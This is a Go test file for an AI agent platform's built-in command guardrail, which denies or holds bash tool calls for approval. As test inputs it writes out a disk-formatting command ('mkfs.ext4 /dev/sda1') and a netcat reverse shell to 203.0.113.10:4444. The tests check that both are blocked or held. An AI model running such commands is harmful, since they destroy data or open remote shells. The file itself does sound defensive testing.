package fence

// The built-in non-executable list judges command-like calls on the fence's
// own tool.before hook, before the instance fence and every policy concern:
// a deny row refuses with the platform-control message, a review row holds
// on the ordinary approval lifecycle. The corpus carries its own assertion
// samples (hit must match, near-miss must not, validated at generation
// time); this file re-checks them against the committed generated table, so
// a hand-edited generated file cannot ship.

import (
	"context"
	"strings"
	"testing"
	"time"

	"github.com/chainreactors/cyber/aop"
	operationpb "github.com/chainreactors/cyber/aop/operation"
	"github.com/chainreactors/cyber/core/events"
	"github.com/chainreactors/cyber/core/operation"
	toolhooks "github.com/chainreactors/cyber/core/tool/hooks"
	guardrailext "github.com/chainreactors/cyber/exts/guardrail"
	"github.com/chainreactors/cyber/tools/resources"
)

// The corpus is the spec's row table made executable: 21 deny rows, 12
// review rows, each with a hit sample that must match, a near-miss sample
// that must not, and a denial phrase for its category.
func TestBuiltinRowsCarryValidSamples(t *testing.T) {
	deny, review := 0, 0
	for _, row := range resources.GuardrailBuiltinRows {
		switch row.Action {
		case builtinActionDeny:
			deny++
		case builtinActionReview:
			review++
		default:
			t.Errorf("%s: action %q is neither deny nor review", row.ID, row.Action)
		}
		if row.Desc == "" || row.Category == "" {
			t.Errorf("%s: incomplete row (desc %q, category %q)", row.ID, row.Desc, row.Category)
		}
		if _, ok := builtinCategoryPhrases[row.Category]; !ok {
			t.Errorf("%s: category %q has no denial phrase", row.ID, row.Category)
		}
		if len(row.Hit) == 0 || len(row.Miss) == 0 {
			t.Fatalf("%s: needs at least one hit and one miss sample", row.ID)
		}
		for _, sample := range row.Hit {
			if !row.Pattern.MatchString(sample) {
				t.Errorf("%s: hit sample does not match: %s", row.ID, sample)
			}
		}
		for _, sample := range row.Miss {
			if row.Pattern.MatchString(sample) {
				t.Errorf("%s: miss sample matches: %s", row.ID, sample)
			}
		}
		if want := "builtin." + row.ID + " (" + row.Desc + ")"; builtinReason(row) != want {
			t.Errorf("%s: reason = %q, want %q", row.ID, builtinReason(row), want)
		}
	}
	if deny != 21 || review != 12 {
		t.Fatalf("corpus has %d deny / %d review rows, want 21 / 12", deny, review)
	}
}

// The model-facing denial always carries the platform-control prefix, the
// category phrase and the raw reason — the model must be able to tell this
// is platform control, not target-side defense.
func TestBuiltinDenyMessageCarriesPrefixPhraseAndRawReason(t *testing.T) {
	for _, row := range resources.GuardrailBuiltinRows {
		reason := builtinReason(row)
		msg := builtinDenyMessage(reason, row.Category)
		if !strings.HasPrefix(msg, "【4zrcin 平台管控·非目标防御】") {
			t.Errorf("%s: denial lacks the platform-control prefix: %s", row.ID, msg)
		}
		if !strings.Contains(msg, builtinCategoryPhrases[row.Category]) {
			t.Errorf("%s: denial lacks the category phrase: %s", row.ID, msg)
		}
		if !strings.Contains(msg, reason) {
			t.Errorf("%s: denial lacks the raw reason: %s", row.ID, msg)
		}
	}
}

// A deny row refuses on admit with the platform-control message; the audit
// row keeps the raw reason — no prefix, no message text.
func TestAdmitBuiltinDenyRow(t *testing.T) {
	e, _, collected := redlineFixture(t)
	invocation := operation.Invocation{SessionID: "sess-bd", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	deny, _ := e.admit(ctx, toolhooks.CallEvent{
		Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"mkfs.ext4 /dev/sda1"}`)}},
		Operation: &operationpb.Ref{OperationId: "op-bd"},
	})
	if deny.Deny == nil {
		t.Fatal("a builtin deny row passed")
	}
	if !strings.Contains(deny.Deny.Error(), "【4zrcin 平台管控·非目标防御】") ||
		!strings.Contains(deny.Deny.Error(), "格式化或覆写磁盘") {
		t.Fatalf("deny text is not the platform-control message: %v", deny.Deny)
	}

	events := collected()
	if len(events) != 1 {
		t.Fatalf("deny published %d events, want one builtin Decision", len(events))
	}
	var decision guardrailext.Decision
	if extension := events[0].Payload; extension == nil || !extension.MessageIs(&decision) || extension.UnmarshalTo(&decision) != nil {
		t.Fatal("deny payload is not a Decision")
	}
	if decision.Action != guardrailext.Action_ACTION_BLOCK {
		t.Fatalf("deny decision action = %v, want BLOCK", decision.Action)
	}
	// The audit reason is the raw rule identity: the message never leaks into it.
	if !strings.HasPrefix(decision.Reason, "builtin.b-disk-mkfs (") ||
		strings.Contains(decision.Reason, "平台管控") {
		t.Fatalf("deny decision reason = %q, want the raw builtin.<id> form", decision.Reason)
	}
}

// A review row holds on the ordinary approval lifecycle: unapproved it
// refuses when the review expires; the operator's approval releases it.
func TestAdmitBuiltinReviewRow(t *testing.T) {
	e, rt, collected := redlineFixture(t)
	invocation := operation.Invocation{SessionID: "sess-br", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	call := func(op string) toolhooks.CallEvent {
		return toolhooks.CallEvent{
			Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"nc -e /bin/sh 203.0.113.10 4444"}`)}},
			Operation: &operationpb.Ref{OperationId: op},
		}
	}

	// Not approved: the hold refuses when the review expires (the approval
	// runtime's test timeout is 2s).
	done := make(chan toolhooks.Admission, 1)
	go func() {
		admission, _ := e.admit(ctx, call("op-br-1"))
		done <- admission
	}()
	deadline := time.After(2 * time.Second)
	for len(collected()) == 0 {
		select {
		case <-deadline:
			t.Fatal("review row neither held nor resolved")
		default:
			time.Sleep(10 * time.Millisecond)
		}
	}
	select {
	case admission := <-done:
		if admission.Deny == nil {
			t.Fatal("an expired review released the call")
		}
	case <-time.After(4 * time.Second):
		t.Fatal("expired review did not resolve")
	}

	// Approved through the ordinary RPC: the same row releases the call. The
	// first review emitted two events (pending, expired), so the third event
	// is this review's pending snapshot.
	done = make(chan toolhooks.Admission, 1)
	go func() {
		admission, _ := e.admit(ctx, call("op-br-2"))
		done <- admission
	}()
	deadline = time.After(2 * time.Second)
	for len(collected()) < 3 {
		select {
		case <-deadline:
			t.Fatal("second review row neither held nor resolved")
		default:
			time.Sleep(10 * time.Millisecond)
		}
	}
	resolveCtx := operation.ContextWithInvocation(context.Background(), operation.Invocation{SessionID: "sess-br", Emitter: "control"})
	if err := rt.Resolve(resolveCtx, "op-br-2", true); err != nil {
		t.Fatal(err)
	}
	select {
	case admission := <-done:
		if admission.Deny != nil {
			t.Fatalf("approved review row still denied: %v", admission.Deny)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("approval did not release the held call")
	}
}

// Without a bound approval runtime the hold cannot happen, so the review row
// fails closed (same as the instance red lines).
func TestAdmitBuiltinReviewRowFailsClosedWithoutRuntime(t *testing.T) {
	e := &Extension{stream: events.New()}
	invocation := operation.Invocation{SessionID: "sess-bfc", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	deny, _ := e.admit(ctx, toolhooks.CallEvent{
		Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"nc -e /bin/sh 203.0.113.10 4444"}`)}},
		Operation: &operationpb.Ref{OperationId: "op-bfc"},
	})
	if deny.Deny == nil {
		t.Fatal("a review row passed without a bound approval runtime")
	}
	if !strings.Contains(deny.Deny.Error(), "builtin.b-rev-netcat") {
		t.Fatalf("fail-closed denial lost the row identity: %v", deny.Deny)
	}
}

// A benign command produces no builtin denial and no events — the zero
// false-positive baseline for the fence's own stage.
func TestAdmitBuiltinBenignCommandPasses(t *testing.T) {
	e, _, collected := redlineFixture(t)
	invocation := operation.Invocation{SessionID: "sess-bb", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	for _, command := range []string{"nmap -sV 10.0.0.5", "ls -la /tmp", "cat /etc/passwd"} {
		allowed, _ := e.admit(ctx, toolhooks.CallEvent{
			Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"` + command + `"}`)}},
			Operation: &operationpb.Ref{OperationId: "op-bb"},
		})
		if allowed.Deny != nil {
			t.Fatalf("%q was refused by the builtin list: %v", command, allowed.Deny)
		}
	}
	if events := len(collected()); events != 0 {
		t.Fatalf("benign commands published %d events, want 0", events)
	}
}
